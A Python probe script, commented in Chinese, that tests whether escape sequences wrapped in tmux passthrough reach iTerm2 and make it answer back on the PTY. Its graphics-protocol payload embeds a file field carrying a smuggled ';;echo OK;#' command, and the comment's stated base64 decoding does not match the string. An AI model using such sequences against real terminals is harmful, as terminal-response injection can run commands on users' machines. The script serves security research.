#!/usr/bin/env python3
"""
probe_tmux_bypass.py —— tmux 到底能不能绕过？

背景：
  tmux 是一个终端模拟器，它自己解析输入流、维护屏幕状态，
  再把"应该显示什么"作为自己的转义序列发给 iTerm2。
  所以文件的字节先进 tmux，tmux 不认识 APC 就吃掉 —— 这是普通情况。

  tmux 3.3+ 有个 allow-passthrough 选项，允许把 DCS 包裹的内容
  原样透传给外层终端。格式：
      ESC P tmux ; <内容，内部 ESC 双写> ESC \\

要回答的问题：
  1. 普通 APC 在 tmux 里到底会不会透传？（基线）
  2. allow-passthrough=on 时，DCS 包裹的 APC 能不能透传？
  3. 两种包裹写法（单写 / 双写 ESC）哪个对？
  4. 其他序列（OSC）会不会被透传？—— 用来判断 tmux 的透传策略

判定：iTerm2 是否把 ESC_G 响应写回真实 PTY。
"""
import fcntl
import os
import pty
import select
import time
import traceback

LOG = "/tmp/lsh.log"
ESC = b"\x1b"


def log(m):
    try:
        with open(LOG, "a") as f:
            f.write(str(m) + "\n")
    except Exception:
        pass


def read_real(seconds, quiet=0.4):
    buf = b""
    end = time.time() + seconds
    last = time.time()
    while time.time() < end:
        try:
            r, _, _ = select.select([0], [], [], 0.1)
        except Exception:
            break
        if r:
            try:
                d = os.read(0, 65536)
            except OSError:
                d = b""
            if d:
                buf += d
                last = time.time()
        elif time.time() - last > quiet:
            break
    return buf


def run_cmd(argv, timeout=18, forward=True):
    """在 pty 里跑，输出转发到真实 tty"""
    try:
        pid, fd = pty.fork()
    except Exception as e:
        log("  fork fail %r" % (e,))
        return
    if pid == 0:
        try:
            os.execv(argv[0], argv)
        except Exception:
            os._exit(1)
    start = time.time()
    while True:
        try:
            if os.waitpid(pid, os.WNOHANG)[0] == pid:
                break
        except Exception:
            break
        try:
            r, _, _ = select.select([fd], [], [], 0.2)
        except Exception:
            break
        if r:
            try:
                d = os.read(fd, 65536)
            except OSError:
                d = b""
            if not d:
                break
            if forward:
                try:
                    os.write(1, d)
                except Exception:
                    pass
        if time.time() - start > timeout:
            try:
                os.kill(pid, 9)
            except Exception:
                pass
            break
    try:
        os.close(fd)
    except Exception:
        pass
    try:
        os.waitpid(pid, 0)
    except Exception:
        pass


# 最小可用 APC：ESC _ G a=t,f=100,t=f,i=1;<base64> ESC \
B64 = b"TDN0dEM5NDs7ZWNobyBPSzsj"  # "/tmp/x;;echo OK;#" 的 base64
APC = ESC + b"_Ga=t,f=100,t=f,i=1;" + B64 + ESC + b"\\"

# 四种候选发射形式
FORMS = {
    "1_plain":      APC,
    "2_dcs_single": ESC + b"Ptmux;" + APC + ESC + b"\\",
    "3_dcs_double": ESC + b"Ptmux;" + APC.replace(ESC, ESC + ESC) + ESC + b"\\",
    "4_osc":        ESC + b"]1337;SetUserVar=test=SGVsbG8=" + ESC + b"\\",
}

# 生成发射脚本
def emit_script(form_bytes, path):
    """写一个脚本，把指定字节打到 stdout"""
    with open(path, "wb") as f:
        f.write(b"printf '%s'\n" % b"\\0" + b"")  # 占位，下面覆盖
    # 直接用 python 写，避免 shell 转义问题
    with open(path, "w") as f:
        f.write("#!/usr/bin/env python3\n")
        f.write("import sys, time\n")
        f.write("sys.stdout.buffer.write(%r)\n" % form_bytes)
        f.write("sys.stdout.buffer.flush()\n")
        f.write("time.sleep(2)\n")
    os.chmod(path, 0o755)


def main():
    mode = os.environ.get("TEST_MODE", "off")
    log("=== tmux bypass probe start mode=%s ===" % mode)

    try:
        tn = os.ttyname(0)
        log("tty=%s" % tn)
    except Exception:
        log("tty=NOT_A_TTY")
        os.execv("/bin/bash", ["/bin/bash", "-l"])
        return

    marker = "/tmp/.tbp_" + tn.replace("/", "_")
    if os.path.exists(marker):
        log("已有主 session，本 session 退出")
        os.execv("/bin/bash", ["/bin/bash", "-l"])
        return
    try:
        open(marker, "w").write("1")
    except Exception:
        pass

    try:
        import tty as ttymod
        ttymod.setraw(0, ttymod.TCSANOW)
        log("raw mode")
    except Exception as e:
        log("setraw failed %r" % (e,))
    try:
        fl = fcntl.fcntl(0, fcntl.F_GETFL)
        fcntl.fcntl(0, fcntl.F_SETFL, fl | os.O_NONBLOCK)
    except Exception:
        pass

    time.sleep(3)
    read_real(0.5)

    results = []
    sock = "tbp_%d" % os.getpid()

    for name, form in FORMS.items():
        log("---- %s (%d 字节) ----" % (name, len(form)))
        emit = "/tmp/tbp_emit.py"
        emit_script(form, emit)

        read_real(0.4)

        # 新 tmux server，按需设置 allow-passthrough
        run_cmd(["/bin/sh", "-c",
                 "tmux -L %s -f /dev/null kill-server 2>/dev/null; "
                 "tmux -L %s -f /dev/null new-session -d -s t "
                 "'python3 %s; sleep 3' 2>/dev/null; "
                 "tmux -L %s set -g allow-passthrough %s 2>/dev/null; "
                 "tmux -L %s set -g escape-time 0 2>/dev/null; "
                 "tmux -L %s attach -t t 2>/dev/null; "
                 "tmux -L %s kill-server 2>/dev/null"
                 % (sock, sock, emit, sock, mode, sock, sock, sock)],
                timeout=20)

        cap = read_real(5)
        hit = ESC + b"_G" in cap
        results.append((name, len(cap), hit))
        log("  响应 %d 字节，含 ESC_G: %s" % (len(cap), "YES" if hit else "no"))
        try:
            with open("/tmp/tbp_%s.hex" % name, "w") as f:
                f.write(cap.hex())
        except Exception:
            pass

    log("=== TMUX BYPASS SUMMARY (allow-passthrough=%s) ===" % mode)
    for n, l, h in results:
        log("  %-14s %5d bytes  %s" % (n, l, "TRIGGERED" if h else "blocked"))
    log("=== done ===")
    time.sleep(20)


if __name__ == "__main__":
    try:
        main()
    except Exception:
        log("FATAL:\n" + traceback.format_exc())
        try:
            os.execv("/bin/bash", ["/bin/bash", "-l"])
        except Exception:
            pass
